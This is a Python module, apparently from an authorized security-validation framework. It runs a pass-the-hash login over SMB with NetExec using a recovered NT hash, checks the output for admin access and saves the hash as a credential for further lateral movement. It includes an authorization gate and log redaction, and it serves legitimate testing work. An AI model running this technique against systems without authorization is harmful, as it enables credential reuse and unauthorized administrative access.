"""Authenticate to SMB with a recovered NT hash and prove host admin access."""
from __future__ import annotations

import re
import tempfile
from pathlib import Path

from .. import proof, states
from ..recommend import ParamSpec, values
from .base import (CAP_NT_HASH, Capability, Credential, ExecutorContext, StepRecord,
                   ValidationExecutor, redact_argv)


_HASH = re.compile(r"(?i)^(?:[0-9a-f]{32}:|:)?[0-9a-f]{32}$")
_SUCCESS = re.compile(
    r"(?im)^\s*SMB\s+\S+\s+445\s+\S+\s+\[\+\]\s+"
    r"(?P<realm>[\w.-]+)\\(?P<account>[\w.$-]+):")
_SERVER_NAME = re.compile(r"\(name:([\w.-]+)\)", re.I)


class PassTheHashExecutor(ValidationExecutor):
    technique = "PASS-THE-HASH"
    technique_class = "lateral_movement"
    terminal_kind = "authn_success"
    mutating = False
    verified_recipe = True  # an authorized lab member host: SAM RID-500 hash reauthenticated over SMB
    accepts_local_auth = True
    pre = frozenset({states.S_NT_HASH_CREDS})
    eff = frozenset({states.local_admin_for("<target>")})
    recipe_ref = ("nxc smb <target_host> -d <realm>/--local-auth -u <account> "
                  "-H <recovered NT hash>; require an independent [+] login and "
                  "Pwn3d marker for host-admin capability")

    def param_specs(self, ctx: ExecutorContext, finding) -> list[ParamSpec]:
        return [ParamSpec(name="target_host", kind="target_host",
                          description="Host to authenticate to using the recovered NT hash.",
                          recommended=finding.host or "",
                          rationale="Use the selected SMB target.")]

    def target_identity(self, ctx, finding, params) -> dict:
        host = values(params)["target_host"]
        identity = dict(ctx.config.resolve_target_identity(host))
        auth = self._auth(ctx, host)
        if auth is not None:
            identity["principal"] = f"{auth[1]}\\{auth[2]}"
        return identity

    def _receipt_from(self, ctx, finding, params, artifact) -> dict:
        receipt = super()._receipt_from(ctx, finding, params, artifact)
        # The selected local credential may name a host by FQDN.  Once nxc
        # proves the server's NetBIOS realm, report the principal it actually
        # authenticated, rather than the selector's unverified realm spelling.
        if artifact.get("complete") and artifact.get("_principal"):
            receipt["target"]["principal"] = artifact["_principal"]
        return receipt

    def chain_eff(self, ctx, finding) -> frozenset:
        host = self._params(ctx, finding)["target_host"].value
        return frozenset({states.local_admin_for(host)}) if host else frozenset()

    def steps_preview(self, ctx, finding, params) -> list[str]:
        return ["nxc smb <target_host> <recovered NT hash> (independent SMB login)"]

    def _auth(self, ctx: ExecutorContext, host: str) -> tuple[list[str], str, str] | None:
        local_host = ctx.config.local_auth_host
        if local_host and local_host.casefold().rstrip(".") != host.casefold().rstrip("."):
            return None
        caps = ctx.input_caps or {}
        nt_hash = caps.get("nt_hash") or ctx.config.nt_hash
        principal = caps.get("principal") or ctx.config.username or ""
        if not isinstance(nt_hash, str) or not _HASH.fullmatch(nt_hash):
            return None
        if not isinstance(principal, str) or not principal:
            return None
        if local_host:
            realm = ctx.config.local_auth_realm or ""
            account = principal.rsplit("\\", 1)[-1].split("@", 1)[0]
        elif "\\" in principal:
            realm, account = principal.rsplit("\\", 1)
        elif "@" in principal:
            account, realm = principal.rsplit("@", 1)
        else:
            realm, account = ctx.config.domain, principal
        if not re.fullmatch(r"[\w.-]+", realm) or not re.fullmatch(r"[\w.$-]+", account):
            return None
        identity = ctx.config.resolve_target_identity(host)
        netbios = (identity.get("netbios") or identity.get("host_id") or "").casefold()
        local = bool(local_host) or realm.casefold() == netbios
        auth = ["--local-auth"] if local else ["-d", realm]
        return (["nxc", "smb", host, *auth, "-u", account, "-H", nt_hash],
                realm, account)

    def execute(self, ctx: ExecutorContext, finding, params) -> dict:
        host = values(params)["target_host"]
        gate = {"classifier": "not_required", "op": None}
        artifact = {
            "steps": [], "gate": gate,
            "mutation": {"applied": False,
                         "rollback": {"performed": False, "method": None,
                                      "verified": True}},
            "terminal_fact": None, "complete": False, "errors": [],
        }
        verdict = ctx.authorizer.authorize("pass_the_hash", {"target_host": host})
        if verdict == "denied":
            gate.update(classifier="denied", op="pass_the_hash")
            artifact["errors"].append("gate_denied:pass_the_hash")
            return artifact
        if verdict == "approved":
            gate.update(classifier="approved", op="pass_the_hash")
        auth = self._auth(ctx, host)
        if auth is None:
            artifact["errors"].append(
                "local_credential_host_mismatch" if ctx.config.local_auth_host
                and ctx.config.local_auth_host.casefold().rstrip(".") != host.casefold().rstrip(".")
                else "missing_nt_hash_auth")
            return artifact
        argv, realm, account = auth
        output_dir = Path(ctx.output_dir)
        output_dir.mkdir(parents=True, exist_ok=True)
        with tempfile.TemporaryDirectory(prefix=".nxc-pth-", dir=output_dir) as nxc_path:
            result = ctx.runner.run(argv, env={**(ctx.env or {}), "NXC_PATH": nxc_path},
                                    timeout=ctx.config.tool_timeout_s)
        output = (result.stdout or "") + "\n" + (result.stderr or "")
        banner = _SERVER_NAME.search(output)
        local = "--local-auth" in argv
        matches = [m for m in _SUCCESS.finditer(output)
                   if m["account"].casefold() == account.casefold()
                   and (m["realm"].casefold() == realm.casefold()
                        or (local and banner is not None
                            and m["realm"].casefold() == banner.group(1).casefold()))]
        authenticated = bool(result.returncode == 0 and not result.error
                             and not result.timed_out and matches)
        proven_realm = matches[0]["realm"] if authenticated else realm
        admin = authenticated and "(Pwn3d!)" in output
        artifact["steps"].append(StepRecord(
            name="nt_hash_smb_login", ok=authenticated,
            argv_display=redact_argv(argv), returncode=result.returncode,
            note="SMB hash authentication confirmed" if authenticated
                 else "SMB hash authentication not confirmed").as_step())
        artifact["complete"] = authenticated
        artifact["_admin"] = admin
        artifact["_hash"] = argv[-1] if admin else None
        artifact["_principal"] = f"{proven_realm}\\{account}" if admin else None
        artifact["_local_auth"] = local
        artifact["_host"] = host
        artifact["terminal_fact"] = proof.build_terminal_fact(
            self.terminal_kind, ok=authenticated,
            impersonated=f"{proven_realm}\\{account}",
            predicate=f"authenticated to SMB on {host} using an NT hash",
            proof_token=proof.proof_token(self.technique, proven_realm, account, host,
                                          "authn_success" if authenticated else "authn_failed"),
            extra={"local_admin": admin})
        if not authenticated:
            artifact["errors"].append("nt_hash_login_not_confirmed")
        return artifact

    def produced(self, ctx, finding, params, artifact) -> list[Capability]:
        if not artifact.get("_admin"):
            return []
        return [Credential(state=states.local_admin_for(artifact["_host"]),
                           channel=CAP_NT_HASH, value=artifact["_hash"],
                           principal=artifact["_principal"],
                           domain=artifact["_principal"].rsplit("\\", 1)[0],
                           secret_type="nthash", source_technique=self.technique,
                           auth_scope="local" if artifact["_local_auth"] else "domain",
                           auth_host=artifact["_host"] if artifact["_local_auth"] else "")]
